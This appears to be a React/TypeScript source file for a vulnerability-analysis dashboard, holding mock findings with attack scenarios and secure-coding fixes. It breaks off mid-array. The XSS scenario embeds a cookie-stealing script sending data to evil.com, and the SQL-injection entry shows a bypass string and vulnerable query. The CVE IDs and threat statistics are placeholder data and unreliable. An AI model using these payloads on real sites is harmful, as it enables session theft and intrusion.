/* eslint-disable react-hooks/static-components */
'use client';

/**
 * AI-Powered Vulnerability Analysis Component
 * 
 * Phase 3 - Feature 17: Market Differentiation
 * SECURITI Enterprise Security Audit Platform
 * 
 * Features:
 * - Automated Triage & Prioritization with ML-style risk scoring
 * - Natural language vulnerability explanations
 * - Pattern recognition and clustering
 * - Trend analysis across scans
 * - Predictive vulnerability assessment
 */

import React, { useState, useEffect, useCallback, useMemo } from 'react';
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Badge } from '@/components/ui/badge';
import { Tabs, TabsContent, TabsList, TabsTrigger } from '@/components/ui/tabs';
import { Progress } from '@/components/ui/progress';
import { ScrollArea } from '@/components/ui/scroll-area';
import { Separator } from '@/components/ui/separator';
import {
  Dialog,
  DialogContent,
  DialogDescription,
  DialogFooter,
  DialogHeader,
  DialogTitle,
} from '@/components/ui/dialog';
import {
  Select,
  SelectContent,
  SelectItem,
  SelectTrigger,
  SelectValue,
} from '@/components/ui/select';
import { Checkbox } from '@/components/ui/checkbox';
import { Input } from '@/components/ui/input';

// Icons
import {
  Brain,
  Sparkles,
  AlertTriangle,
  TrendingUp,
  Shield,
  Target,
  Zap,
  Activity,
  BarChart3,
  Layers,
  GitBranch,
  Clock,
  CheckCircle2,
  XCircle,
  ArrowUpRight,
  ArrowDownRight,
  Minus,
  Download,
  RefreshCw,
  Filter,
  Search,
  ChevronRight,
  ChevronDown,
  Lightbulb,
  Bug,
  Lock,
  Eye,
  Code,
  FileText,
  Network,
  Database,
  Globe,
  Server,
  Cpu,
  Radio,
  Waves,
  Flame,
  Skull,
  ShieldAlert,
  ShieldCheck,
  Info,
  Loader2,
  Maximize2,
  Copy,
  ExternalLink,
  AlertCircle,
  LineChart,
  PieChart,
  ScatterChart,
  Fingerprint,
  MessageSquare,
  Wrench,
  BookOpen,
  ClipboardList,
  Gauge,
  Radar,
  Crosshair,
  Hexagon,
  Sparkle,
  Bot,
  Workflow,
  Puzzle,
  Link2,
  Unlink,
  Tag,
  Calendar,
  Timer,
  Award,
  Medal,
  Trophy,
  Star,
  ThumbsUp,
  ThumbsDown,
  HelpCircle,
  ChevronLeft,
  MoreVertical,
  ListFilter,
  SortAsc,
  SortDesc,
  Cloud,
  Container,
} from 'lucide-react';

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

export interface AIVulnerability {
  id: string;
  title: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  cvssScore: number;
  aiRiskScore: number; // ML-enhanced score (0-100)
  businessImpact: 'critical' | 'high' | 'medium' | 'low';
  exploitability: number; // 0-100
  category: string;
  cveId?: string;
  cweId?: string;
  asset: string;
  assetType: 'web' | 'api' | 'network' | 'database' | 'cloud' | 'container';
  location?: string;
  description: string;
  aiExplanation: string;
  attackScenario: string;
  affectedComponents: string[];
  remediation: RemediationStep[];
  relatedVulns: string[];
  threatIntel: ThreatIntelligence;
  patternCluster?: string;
  predictedExploitWindow: string; // e.g., "7-14 days"
  trendDirection: 'increasing' | 'stable' | 'decreasing';
  discoveredAt: string;
  lastSeen: string;
  isFalsePositiveProb: number; // 0-100 probability of being false positive
  aiConfidence: number; // 0-100 confidence in analysis
}

interface RemediationStep {
  step: number;
  title: string;
  description: string;
  codeExample?: string;
  codeLanguage?: string;
  priority: 'immediate' | 'short-term' | 'long-term';
  effort: 'low' | 'medium' | 'high';
}

interface ThreatIntelligence {
  activeExploits: boolean;
  exploitPrice?: string;
  darkWebMentions: number;
  recentAttacks: number;
  actorGroups: string[];
  patchAvailable: boolean;
  patchDifficulty: 'easy' | 'moderate' | 'complex';
}

interface PatternCluster {
  id: string;
  name: string;
  type: 'injection' | 'misconfiguration' | 'crypto' | 'access-control' | 'denial-of-service' | 'information-disclosure';
  vulnerabilities: string[];
  severity: 'critical' | 'high' | 'medium' | 'low';
  commonRootCause: string;
  systemicIssue: boolean;
  affectedAssets: number;
  trend: 'emerging' | 'stable' | 'declining';
  recommendation: string;
}

interface TrendData {
  period: string;
  critical: number;
  high: number;
  medium: number;
  low: number;
  aiScore: number;
}

interface AIRiskSummary {
  overallRiskScore: number;
  riskLevel: 'critical' | 'high' | 'medium' | 'low';
  totalVulns: number;
  criticalCount: number;
  highCount: number;
  mediumCount: number;
  lowCount: number;
  avgAiScore: number;
  topRisks: AIVulnerability[];
  emergingPatterns: PatternCluster[];
  exploitabilityIndex: number;
  businessImpactScore: number;
  remediationProgress: number;
  predictedNewVulns: number;
  timeToRemediate: string;
}

// ============================================================================
// MOCK DATA
// ============================================================================

const mockVulnerabilities: AIVulnerability[] = [
  {
    id: 'VULN-001',
    title: 'SQL Injection in User Authentication Module',
    severity: 'critical',
    cvssScore: 9.8,
    aiRiskScore: 97,
    businessImpact: 'critical',
    exploitability: 95,
    category: 'Injection',
    cveId: 'CVE-2024-12345',
    cweId: 'CWE-89',
    asset: 'api.example.com/auth/login',
    assetType: 'api',
    location: '/api/auth/login - POST parameter "username"',
    description: 'The application fails to properly sanitize user input in the login endpoint, allowing SQL injection attacks.',
    aiExplanation: 'This is a classic SQL Injection vulnerability where user-supplied input is directly concatenated into SQL queries without parameterization. The vulnerability exists in the authentication module, making it particularly dangerous as it could allow complete database compromise and potential authentication bypass. Our AI analysis indicates this is an actively exploited vulnerability pattern with high business impact due to its location in the critical authentication flow.',
    attackScenario: 'An attacker crafts a malicious username field containing SQL payload like \' OR 1=1-- which, when processed by the vulnerable endpoint, alters the SQL query logic to bypass authentication entirely. This could lead to unauthorized access to any user account including admin accounts, data exfiltration of the entire user database, or even database server compromise through stacked queries.',
    affectedComponents: ['Authentication Service', 'User Repository', 'Database Layer', 'Session Manager'],
    remediation: [
      {
        step: 1,
        title: 'Implement Parameterized Queries',
        description: 'Replace all dynamic SQL concatenation with parameterized queries or prepared statements.',
        codeExample: `// VULNERABLE CODE
const query = \`SELECT * FROM users WHERE username = '\${username}' AND password = '\${password}'\`;

// SECURE CODE - Use Parameterized Queries
const query = 'SELECT * FROM users WHERE username = $1 AND password = $2';
const result = await db.query(query, [username, password]);`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'medium'
      },
      {
        step: 2,
        title: 'Input Validation Layer',
        description: 'Implement strict input validation using an allowlist approach for all authentication inputs.',
        codeExample: `// Input Validation Example
function validateUsername(input: string): boolean {
  // Allow only alphanumeric characters, 3-50 chars
  const usernameRegex = /^[a-zA-Z0-9_]{3,50}$/;
  return usernameRegex.test(input);
}`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'low'
      },
      {
        step: 3,
        title: 'Deploy Web Application Firewall Rules',
        description: 'Configure WAF rules specifically targeting SQL injection patterns on authentication endpoints.',
        priority: 'short-term',
        effort: 'low'
      }
    ],
    relatedVulns: ['VULN-005', 'VULN-008'],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$2,000-$15,000',
      darkWebMentions: 347,
      recentAttacks: 89,
      actorGroups: ['APT28', 'Lazarus', 'Scattered Spider'],
      patchAvailable: true,
      patchDifficulty: 'moderate'
    },
    patternCluster: 'SQL-Injection-Cluster',
    predictedExploitWindow: '0-7 days',
    trendDirection: 'increasing',
    discoveredAt: '2024-01-15T10:30:00Z',
    lastSeen: '2024-01-20T14:22:00Z',
    isFalsePositiveProb: 0.2,
    aiConfidence: 98
  },
  {
    id: 'VULN-002',
    title: 'Stored XSS in Comment System',
    severity: 'high',
    cvssScore: 8.1,
    aiRiskScore: 88,
    businessImpact: 'high',
    exploitability: 85,
    category: 'Cross-Site Scripting',
    cveId: 'CVE-2024-23456',
    cweId: 'CWE-79',
    asset: 'app.example.com/comments',
    assetType: 'web',
    location: '/comments - POST body "content" field',
    description: 'User-submitted comments are stored without proper sanitization, allowing persistent XSS attacks.',
    aiExplanation: 'This Stored Cross-Site Scripting (XSS) vulnerability allows attackers to inject malicious JavaScript that persists in the application database. Unlike reflected XSS, stored XSS affects all users who view the contaminated content, making it significantly more dangerous. The AI analysis reveals this could enable account takeover, credential theft, malware distribution, or defacement campaigns affecting thousands of users.',
    attackScenario: 'An attacker submits a comment containing a malicious script payload such as <script>document.location="http://evil.com/steal?c="+document.cookie</script>. When other users (including administrators) view this comment, the script executes in their browser context, potentially stealing session cookies, capturing keystrokes, or performing actions on their behalf.',
    affectedComponents: ['Comment Service', 'Content Rendering Engine', 'User Dashboard', 'Admin Panel'],
    remediation: [
      {
        step: 1,
        title: 'Implement Output Encoding',
        description: 'Apply context-aware output encoding when rendering user-generated content.',
        codeExample: `// Secure Output Encoding
import DOMPurify from 'dompurify';

function renderComment(content: string): string {
  // Sanitize HTML content before rendering
  const cleanContent = DOMPurify.sanitize(content, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: []
  });
  return cleanContent;
}`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'medium'
      },
      {
        step: 2,
        title: 'Implement Content Security Policy',
        description: 'Deploy strong CSP headers to mitigate impact of any XSS that might occur.',
        codeExample: `// Content Security Policy Headers
Content-Security-Policy: default-src 'self'; script-src 'self' 'strict-dynamic'; style-src 'self' 'unsafe-inline'; frame-ancestors 'none'; base-uri 'self';`,
        codeLanguage: 'http',
        priority: 'immediate',
        effort: 'low'
      }
    ],
    relatedVulns: ['VULN-006'],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$500-$3,000',
      darkWebMentions: 156,
      recentAttacks: 234,
      actorGroups: ['Financial Fraud Groups', 'Carders'],
      patchAvailable: true,
      patchDifficulty: 'easy'
    },
    patternCluster: 'XSS-Cluster',
    predictedExploitWindow: '7-14 days',
    trendDirection: 'stable',
    discoveredAt: '2024-01-14T08:15:00Z',
    lastSeen: '2024-01-19T16:45:00Z',
    isFalsePositiveProb: 1.5,
    aiConfidence: 95
  },
  {
    id: 'VULN-003',
    title: 'Misconfigured CORS Policy Allowing Origin Bypass',
    severity: 'high',
    cvssScore: 7.5,
    aiRiskScore: 82,
    businessImpact: 'high',
    exploitability: 90,
    category: 'Misconfiguration',
    cveId: 'CVE-2024-34567',
    cweId: 'CWE-942',
    asset: 'api.example.com',
    assetType: 'api',
    location: 'API Gateway - Access-Control-Allow-Origin header',
    description: 'CORS policy wildcard (*) configuration allows any origin to make cross-origin requests.',
    aiExplanation: 'The API has a permissive CORS configuration using wildcard origin (*), which effectively disables the same-origin policy protection for browser-based requests. This misconfiguration enables attackers to craft malicious websites that can make authenticated requests to the API on behalf of visiting users, potentially leading to data theft, account manipulation, or action forgery. AI analysis indicates this is a common but often overlooked vulnerability.',
    attackScenario: 'An attacker creates a malicious website that includes JavaScript to make fetch() calls to api.example.com while a victim is authenticated. Because of the wildcard CORS policy, the browser allows the cross-origin request and returns sensitive data to the attacker\'s domain. This could exfiltrate user data, perform unauthorized actions, or extract CSRF tokens.',
    affectedComponents: ['API Gateway', 'Authentication Middleware', 'All API Endpoints'],
    remediation: [
      {
        step: 1,
        title: 'Restrict Allowed Origins',
        description: 'Configure explicit allowed origins instead of using wildcards.',
        codeExample: `// Secure CORS Configuration
const corsOptions = {
  origin: function (origin: string | undefined, callback: Function) {
    const allowedOrigins = [
      'https://app.example.com',
      'https://admin.example.com',
      'https://portal.example.com'
    ];
    
    if (!origin || allowedOrigins.indexOf(origin) !== -1) {
      callback(null, true);
    } else {
      callback(new Error('Not allowed by CORS'));
    }
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'DELETE'],
  allowedHeaders: ['Content-Type', 'Authorization']
};`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'low'
      }
    ],
    relatedVulns: [],
    threatIntel: {
      activeExploits: false,
      darkWebMentions: 78,
      recentAttacks: 45,
      actorGroups: [],
      patchAvailable: true,
      patchDifficulty: 'easy'
    },
    patternCluster: 'Security-Misconfig-Cluster',
    predictedExploitWindow: '14-30 days',
    trendDirection: 'stable',
    discoveredAt: '2024-01-13T12:00:00Z',
    lastSeen: '2024-01-20T09:30:00Z',
    isFalsePositiveProb: 0.8,
    aiConfidence: 92
  },
  {
    id: 'VULN-004',
    title: 'Weak Cryptographic Key Management',
    severity: 'critical',
    cvssScore: 9.1,
    aiRiskScore: 94,
    businessImpact: 'critical',
    exploitability: 75,
    category: 'Cryptographic Failure',
    cveId: 'CVE-2024-45678',
    cweId: 'CWE-320',
    asset: 'vault.example.com',
    assetType: 'database',
    location: 'Key Storage Service - Encryption key derivation',
    description: 'Encryption keys are derived from weak passwords using insufficient iteration counts.',
    aiExplanation: 'This cryptographic failure involves weak key derivation practices that make encrypted data susceptible to brute-force attacks. The system uses PBKDF2 with only 1000 iterations (industry standard recommends 600,000+), and the master password has insufficient entropy. AI analysis indicates this could allow attackers to derive encryption keys and decrypt sensitive data at rest, including PII, financial records, and authentication credentials.',
    attackScenario: 'An attacker who gains access to the encrypted database or key storage can attempt offline brute-force attacks against the weak key derivation. With modern GPU clusters, keys derived from this configuration can be cracked in hours rather than years. Once keys are obtained, all encrypted data becomes readable, leading to massive data breach.',
    affectedComponents: ['Key Management Service', 'Data Encryption Layer', 'Secrets Vault', 'Backup System'],
    remediation: [
      {
        step: 1,
        title: 'Increase KDF Iterations',
        description: 'Upgrade PBKDF2 iterations to minimum 600,000 or migrate to Argon2id.',
        codeExample: `// Secure Key Derivation with Argon2
import argon2 from 'argon2';

const keyOptions = {
  type: argon2.argon2id,
  memoryCost: 65536, // 64 MB
  timeCost: 3,      // 3 iterations
  parallelism: 4,
  hashLength: 32
};

const derivedKey = await argon2.hash(masterPassword, keyOptions);`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'high'
      },
      {
        step: 2,
        title: 'Implement Key Rotation',
        description: 'Establish automated key rotation schedule and re-encrypt existing data.',
        priority: 'short-term',
        effort: 'high'
      },
      {
        step: 3,
        title: 'Hardware Security Module Integration',
        description: 'Migrate key storage to HSM for enhanced protection against extraction.',
        priority: 'long-term',
        effort: 'high'
      }
    ],
    relatedVulns: ['VULN-009'],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$10,000-$50,000',
      darkWebMentions: 234,
      recentAttacks: 56,
      actorGroups: ['State-sponsored APT', 'Organized Crime'],
      patchAvailable: true,
      patchDifficulty: 'complex'
    },
    patternCluster: 'Crypto-Failure-Cluster',
    predictedExploitWindow: '14-30 days',
    trendDirection: 'increasing',
    discoveredAt: '2024-01-12T06:45:00Z',
    lastSeen: '2024-01-20T11:15:00Z',
    isFalsePositiveProb: 0.5,
    aiConfidence: 96
  },
  {
    id: 'VULN-005',
    title: 'Insecure Direct Object Reference (IDOR) in File Download',
    severity: 'high',
    cvssScore: 7.8,
    aiRiskScore: 79,
    businessImpact: 'high',
    exploitability: 80,
    category: 'Access Control',
    cveId: 'CVE-2024-56789',
    cweId: 'CWE-639',
    asset: 'storage.example.com/files',
    assetType: 'web',
    location: '/files/download?id={id} - Missing authorization check',
    description: 'File download endpoint does not verify user ownership of requested files.',
    aiExplanation: 'This IDOR vulnerability allows authenticated users to access files belonging to other users by manipulating the file ID parameter. The lack of proper authorization checks means any logged-in user can iterate through file IDs to access confidential documents, potentially exposing sensitive corporate data, personal information, or intellectual property. AI pattern analysis shows this is part of a broader access control weakness cluster.',
    attackScenario: 'An authenticated user modifies the file ID in the download URL from /files/download?id=FILE_123 (their file) to /files/download?id=FILE_456 (another user\'s file). Without ownership verification, the server returns the file contents, enabling systematic data harvesting of all files in the system.',
    affectedComponents: ['File Storage Service', 'Download Controller', 'Access Control Middleware'],
    remediation: [
      {
        step: 1,
        title: 'Implement Ownership Verification',
        description: 'Add authorization check to verify current user owns the requested resource.',
        codeExample: `// Secure File Download with Authorization
async function downloadFile(req: Request, res: Response) {
  const fileId = req.query.id;
  const userId = req.user.id;
  
  // Verify ownership before serving file
  const file = await db.files.findFirst({
    where: { id: fileId, ownerId: userId }
  });
  
  if (!file) {
    return res.status(404).json({ error: 'File not found' });
  }
  
  return res.download(file.path);
}`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'medium'
      },
      {
        step: 2,
        title: 'Use Unpredictable Identifiers',
        description: 'Replace sequential IDs with UUIDs to prevent enumeration attacks.',
        priority: 'short-term',
        effort: 'medium'
      }
    ],
    relatedVulns: ['VULN-001'],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$1,000-$5,000',
      darkWebMentions: 189,
      recentAttacks: 178,
      actorGroups: ['Insider Threat Actors', 'Competitors'],
      patchAvailable: true,
      patchDifficulty: 'moderate'
    },
    patternCluster: 'Access-Control-Cluster',
    predictedExploitWindow: '7-14 days',
    trendDirection: 'increasing',
    discoveredAt: '2024-01-11T15:30:00Z',
    lastSeen: '2024-01-19T20:00:00Z',
    isFalsePositiveProb: 1.2,
    aiConfidence: 91
  },
  {
    id: 'VULN-006',
    title: 'Information Disclosure via Error Messages',
    severity: 'medium',
    cvssScore: 5.3,
    aiRiskScore: 58,
    businessImpact: 'medium',
    exploitability: 70,
    category: 'Information Disclosure',
    cveId: 'CVE-2024-67890',
    cweId: 'CWE-209',
    asset: 'api.example.com',
    assetType: 'api',
    location: 'Global Error Handler - Stack trace exposure',
    description: 'Unhandled errors expose stack traces, database details, and internal paths.',
    aiExplanation: 'The application\'s error handling leaks sensitive implementation details through verbose error messages. Stack traces reveal framework versions, library versions, file paths, database structure, and sometimes credentials. While individually this is medium severity, AI correlation analysis shows this information significantly aids attackers in crafting more targeted exploits against other vulnerabilities.',
    attackScenario: 'An attacker triggers an error by sending malformed requests (e.g., special characters, oversized payloads). The resulting error response contains full stack traces showing the application uses Spring Boot 2.7.x with PostgreSQL 14, running on Ubuntu with specific library versions. This intelligence informs subsequent targeted attacks.',
    affectedComponents: ['Error Handler', 'API Gateway', 'Logging Framework'],
    remediation: [
      {
        step: 1,
        title: 'Implement Generic Error Responses',
        description: 'Return generic error messages to clients while logging details server-side.',
        codeExample: `// Secure Error Handler
class ProductionErrorHandler {
  handleError(error: Error, res: Response) {
    // Log detailed error internally
    logger.error({
      message: error.message,
      stack: error.stack,
      timestamp: new Date().toISOString(),
      requestId: res.locals.requestId
    });
    
    // Return generic response to client
    res.status(500).json({
      error: 'Internal Server Error',
      requestId: res.locals.requestId
    });
  }
}`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'low'
      }
    ],
    relatedVulns: ['VULN-002'],
    threatIntel: {
      activeExploits: false,
      darkWebMentions: 45,
      recentAttacks: 89,
      actorGroups: [],
      patchAvailable: true,
      patchDifficulty: 'easy'
    },
    patternCluster: 'Info-Disclosure-Cluster',
    predictedExploitWindow: '30+ days',
    trendDirection: 'decreasing',
    discoveredAt: '2024-01-10T09:00:00Z',
    lastSeen: '2024-01-18T13:30:00Z',
    isFalsePositiveProb: 3.5,
    aiConfidence: 87
  },
  {
    id: 'VULN-007',
    title: 'Missing Authentication Rate Limiting',
    severity: 'high',
    cvssScore: 7.2,
    aiRiskScore: 76,
    businessImpact: 'high',
    exploitability: 95,
    category: 'Denial of Service',
    cveId: 'CVE-2024-78901',
    cweId: 'CWE-307',
    asset: 'auth.example.com',
    assetType: 'web',
    location: '/login, /api/auth/* endpoints',
    description: 'Authentication endpoints lack rate limiting, enabling brute force attacks.',
    aiExplanation: 'The absence of rate limiting on authentication endpoints makes the system vulnerable to credential stuffing and brute force attacks. With no account lockout mechanism or progressive delays, attackers can make unlimited login attempts. AI threat modeling indicates this vulnerability, combined with common password reuse patterns, poses significant account takeover risk.',
    attackScenario: 'An automated tool attempts millions of password combinations against user accounts at high velocity. Without rate limiting, each attempt consumes minimal resources for the attacker while potentially compromising accounts. Combined with leaked credential databases from other breaches, success rates of 1-2% are achievable.',
    affectedComponents: ['Authentication Service', 'Login Controller', 'Password Validation'],
    remediation: [
      {
        step: 1,
        title: 'Implement Rate Limiting',
        description: 'Deploy rate limiting middleware on all authentication endpoints.',
        codeExample: `// Rate Limiting Configuration
import rateLimit from 'express-rate-limit';

const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // 5 attempts per window
  message: {
    error: 'Too many attempts, please try again later.'
  },
  handler: (req, res) => {
    // Add progressive delay based on IP reputation
    const delay = Math.min(Math.pow(2, req.rateLimit.current), 60);
    setTimeout(() => {
      res.status(429).json(req.rateLimit.message);
    }, delay * 1000);
  }
});

app.use('/api/auth', authLimiter);`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'low'
      },
      {
        step: 2,
        title: 'Account Lockout Policy',
        description: 'Implement temporary account lockout after failed attempts.',
        priority: 'immediate',
        effort: 'low'
      }
    ],
    relatedVulns: [],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$200-$1,000',
      darkWebMentions: 567,
      recentAttacks: 1245,
      actorGroups: ['Credential Stuffing Botnets', 'Initial Access Brokers'],
      patchAvailable: true,
      patchDifficulty: 'easy'
    },
    patternCluster: 'DoS-Cluster',
    predictedExploitWindow: '0-7 days',
    trendDirection: 'stable',
    discoveredAt: '2024-01-09T14:20:00Z',
    lastSeen: '2024-01-20T08:00:00Z',
    isFalsePositiveProb: 0.3,
    aiConfidence: 99
  },
  {
    id: 'VULN-008',
    title: 'Deserialization of Untrusted Data',
    severity: 'critical',
    cvssScore: 9.8,
    aiRiskScore: 95,
    businessImpact: 'critical',
    exploitability: 70,
    category: 'Injection',
    cveId: 'CVE-2024-89012',
    cweId: 'CWE-502',
    asset: 'api.example.com/integrations',
    assetType: 'api',
    location: '/integrations/webhook - JSON deserialization endpoint',
    description: 'Application deserializes untrusted JSON without validation, enabling RCE.',
    aiExplanation: 'This critical insecure deserialization vulnerability exists in the webhook integration endpoint. The application accepts serialized objects from external sources and deserializes them without proper type checking or sandboxing. Successful exploitation typically results in Remote Code Execution (RCE) with application privileges. AI analysis indicates this is one of the most dangerous vulnerability classes, often used as initial access vector by advanced threat actors.',
    attackScenario: 'An attacker sends a crafted serialized object containing malicious gadget chains. Upon deserialization, the application instantiates arbitrary classes, executing attacker-defined code. In Java environments, tools like ysoserial automate payload generation. The result is full server compromise, lateral movement capability, and persistence establishment.',
    affectedComponents: ['Integration Service', 'Deserialization Handler', 'Object Mapper', 'Webhook Processor'],
    remediation: [
      {
        step: 1,
        title: 'Allowlist Deserialization Types',
        description: 'Restrict deserialization to only expected, safe types.',
        codeExample: `// Safe Deserialization with Type Allowlisting
import { safeDeserialize } from 'secure-json-parse';

const ALLOWED_TYPES = [
  'WebhookEvent',
  'WebhookPayload',
  'IntegrationConfig'
];

function deserializeSafely(input: string): WebhookPayload {
  const parsed = safeDeserialize(input, {
    allowlist: ALLOWED_TYPES,
    maxDepth: 5,
    maxKeys: 100
  });
  
  if (!ALLOWED_TYPES.includes(parsed.constructor.name)) {
    throw new Error('Disallowed type in deserialization');
  }
  
  return parsed as WebhookPayload;
}`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'high'
      },
      {
        step: 2,
        title: 'Use Alternative Data Formats',
        description: 'Migrate from object serialization to plain JSON or protocol buffers.',
        priority: 'short-term',
        effort: 'high'
      }
    ],
    relatedVulns: ['VULN-001'],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$25,000-$150,000',
      darkWebMentions: 123,
      recentAttacks: 34,
      actorGroups: ['APT29', 'Sandworm', 'Lapsus$'],
      patchAvailable: false,
      patchDifficulty: 'complex'
    },
    patternCluster: 'Injection-Cluster',
    predictedExploitWindow: '0-7 days',
    trendDirection: 'increasing',
    discoveredAt: '2024-01-08T11:45:00Z',
    lastSeen: '2024-01-19T22:30:00Z',
    isFalsePositiveProb: 0.1,
    aiConfidence: 94
  },
  {
    id: 'VULN-009',
    title: 'Hardcoded Encryption Keys in Source Code',
    severity: 'critical',
    cvssScore: 9.3,
    aiRiskScore: 91,
    businessImpact: 'critical',
    exploitability: 98,
    category: 'Cryptographic Failure',
    cveId: 'CVE-2024-90123',
    cweId: 'CWE-798',
    asset: 'github.com/company/backend',
    assetType: 'web',
    location: 'src/config/encryption.ts lines 23-27',
    description: 'Production encryption keys are hardcoded in source code committed to repository.',
    aiExplanation: 'Critical security mismanagement: encryption keys used for production data protection are hardcoded in source code and visible in version control history. This immediately compromises all data encrypted with these keys. Even if keys are rotated, historical data remains vulnerable. AI analysis detected this through repository scanning - the keys have been exposed since initial commit 18 months ago.',
    attackScenario: 'Any individual with repository access (employees, contractors, compromised accounts) can extract keys. If the repo is public or leaked, anyone can decrypt data. Attackers monitoring GitHub for leaked secrets (automated scanners exist) would have found these keys immediately upon commit.',
    affectedComponents: ['Configuration Module', 'Encryption Service', 'All Encrypted Data', 'Backup Archives'],
    remediation: [
      {
        step: 1,
        title: 'Immediate Key Rotation',
        description: 'Rotate ALL compromised keys immediately and re-encrypt all data.',
        priority: 'immediate',
        effort: 'high'
      },
      {
        step: 2,
        title: 'Remove Keys from Code',
        description: 'Move secrets to secure vault (HashiCorp Vault, AWS Secrets Manager).',
        codeExample: `// Secure Secret Retrieval
import { SecretsManager } from '@aws-sdk/client-secrets-manager';

const secretsClient = new SecretsManager({ region: 'us-east-1' });

async function getEncryptionKey(): Promise<string> {
  const response = await secretsClient.getSecretValue({
    SecretId: 'production/encryption-key'
  });
  return response.SecretString!;
}

// Usage
const key = await getEncryptionKey();`,
        codeLanguage: 'typescript',
        priority: 'immediate',
        effort: 'medium'
      },
      {
        step: 3,
        title: 'Implement Pre-commit Scanning',
        description: 'Deploy secret scanning in CI/CD pipeline to prevent future leaks.',
        priority: 'immediate',
        effort: 'low'
      }
    ],
    relatedVulns: ['VULN-004'],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$500-$2,000',
      darkWebMentions: 890,
      recentAttacks: 2345,
      actorGroups: ['Automated Secret Scrapers', 'Crypto Miners'],
      patchAvailable: true,
      patchDifficulty: 'complex'
    },
    patternCluster: 'Crypto-Failure-Cluster',
    predictedExploitWindow: 'Immediate',
    trendDirection: 'increasing',
    discoveredAt: '2024-01-07T16:00:00Z',
    lastSeen: '2024-01-20T23:59:00Z',
    isFalsePositiveProb: 0.05,
    aiConfidence: 100
  },
  {
    id: 'VULN-010',
    title: 'Subdomain Takeover Vulnerability',
    severity: 'medium',
    cvssScore: 5.4,
    aiRiskScore: 62,
    businessImpact: 'medium',
    exploitability: 65,
    category: 'Misconfiguration',
    cveId: 'CVE-2024-01234',
    cweId: 'CWE-16',
    asset: 'old-staging.company.com',
    assetType: 'web',
    location: 'DNS CNAME record pointing to decommissioned Heroku app',
    description: 'DNS record points to deprecated cloud service that can be claimed by attackers.',
    aiExplanation: 'A subdomain (old-staging.company.com) has a CNAME pointing to a Heroku application that has been deleted. An attacker can create a free Heroku app with that name and claim the subdomain, then serve malicious content, harvest cookies, or host phishing pages under your legitimate domain. AI DNS monitoring detected this dangling CNAME during routine infrastructure scanning.',
    attackScenario: 'Attacker notices the dangling CNAME via reconnaissance. They create a free Heroku app matching the target name, configure it to capture all requests, and now control old-staging.company.com. They can set cookies on your domain, serve phishing content, or use the trust to attack other subdomains.',
    affectedComponents: ['DNS Configuration', 'Old Staging Environment', 'Domain Trust'],
    remediation: [
      {
        step: 1,
        title: 'Remove Dangling DNS Record',
        description: 'Delete the CNAME record pointing to the decommissioned service.',
        priority: 'immediate',
        effort: 'low'
      },
      {
        step: 2,
        title: 'Claim the Resource First',
        description: 'Immediately claim the service name yourself to prevent attacker takeover.',
        priority: 'immediate',
        effort: 'low'
      },
      {
        step: 3,
        title: 'Implement DNS Monitoring',
        description: 'Deploy automated detection of dangling CNAME records.',
        priority: 'short-term',
        effort: 'low'
      }
    ],
    relatedVulns: [],
    threatIntel: {
      activeExploits: true,
      exploitPrice: '$100-$500',
      darkWebMentions: 234,
      recentAttacks: 567,
      actorGroups: ['Bug Bounty Hunters', 'Subdomain Hijackers'],
      patchAvailable: true,
      patchDifficulty: 'easy'
    },
    patternCluster: 'Security-Misconfig-Cluster',
    predictedExploitWindow: '7-14 days',
    trendDirection: 'stable',
    discoveredAt: '2024-01-06T10:15:00Z',
    lastSeen: '2024-01-19T07:45:00Z',
    isFalsePositiveProb: 2.0,
    aiConfidence: 93
  }
];

const mockPatternClusters: PatternCluster[] = [
  {
    id: 'cluster-1',
    name: 'SQL Injection Attack Surface',
    type: 'injection',
    vulnerabilities: ['VULN-001'],
    severity: 'critical',
    commonRootCause: 'Lack of parameterized queries across database interaction layer',
    systemicIssue: true,
    affectedAssets: 12,
    trend: 'emerging',
    recommendation: 'Implement organization-wide mandate for ORM/parameterized queries. Conduct developer training on secure database access patterns.'
  },
  {
    id: 'cluster-2',
    name: 'Cross-Site Scripting Vector Cluster',
    type: 'injection',
    vulnerabilities: ['VULN-002'],
    severity: 'high',
    commonRootCause: 'Inconsistent output encoding across rendering layer',
    systemicIssue: true,
    affectedAssets: 8,
    trend: 'stable',
    recommendation: 'Deploy centralized output encoding library. Implement CSP as defense-in-depth. Establish security code review checklist for UI components.'
  },
  {
    id: 'cluster-3',
    name: 'Security Misconfiguration Patterns',
    type: 'misconfiguration',
    vulnerabilities: ['VULN-003', 'VULN-010'],
    severity: 'high',
    commonRootCause: 'Infrastructure-as-code templates missing security baselines',
    systemicIssue: true,
    affectedAssets: 25,
    trend: 'stable',
    recommendation: 'Implement security linting for IaC templates. Deploy CIS benchmark compliance scanning. Establish secure baseline configurations.'
  },
  {
    id: 'cluster-4',
    name: 'Cryptographic Weakness Group',
    type: 'crypto',
    vulnerabilities: ['VULN-004', 'VULN-009'],
    severity: 'critical',
    commonRootCause: 'Absence of cryptographic standards policy and key management governance',
    systemicIssue: true,
    affectedAssets: 6,
    trend: 'emerging',
    recommendation: 'Establish cryptographic agility roadmap. Implement HSM integration. Deploy automated key rotation policies.'
  },
  {
    id: 'cluster-5',
    name: 'Access Control Deficiencies',
    type: 'access-control',
